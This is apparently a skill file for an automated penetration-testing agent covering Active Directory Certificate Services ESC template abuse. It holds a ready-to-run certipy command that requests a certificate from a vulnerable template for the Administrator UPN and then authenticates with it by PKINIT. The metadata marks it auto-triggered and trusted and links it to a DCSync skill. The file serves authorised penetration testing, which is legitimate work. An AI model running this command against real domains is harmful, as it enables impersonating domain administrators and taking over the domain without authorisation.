---
id: gap-active-directory-adcs-specific
name: ADCS ESC1-13 specifics
description: Request and abuse specific ADCS ESC templates.
category: active-directory
triggers: [esc1, esc8, adcs, certipy request]
tools: [certipy]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# ADCS ESC specifics

Requires `AD_DOMAIN`, `AD_USER`, `AD_PASS`, and a vulnerable template.

## Steps

### 1. Request a certificate

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
certipy req -u "$AD_USER@$AD_DOMAIN" -p "$AD_PASS" -dc-ip "{target}" \
  -ca "${AD_CA:-CA}" -template "${AD_TEMPLATE:-Vulnerable}" \
  -upn "${AD_TARGET:-Administrator}@$AD_DOMAIN" 2>&1 | tail -40
```

## Expected

A PFX for the target UPN, then PKINIT authentication.
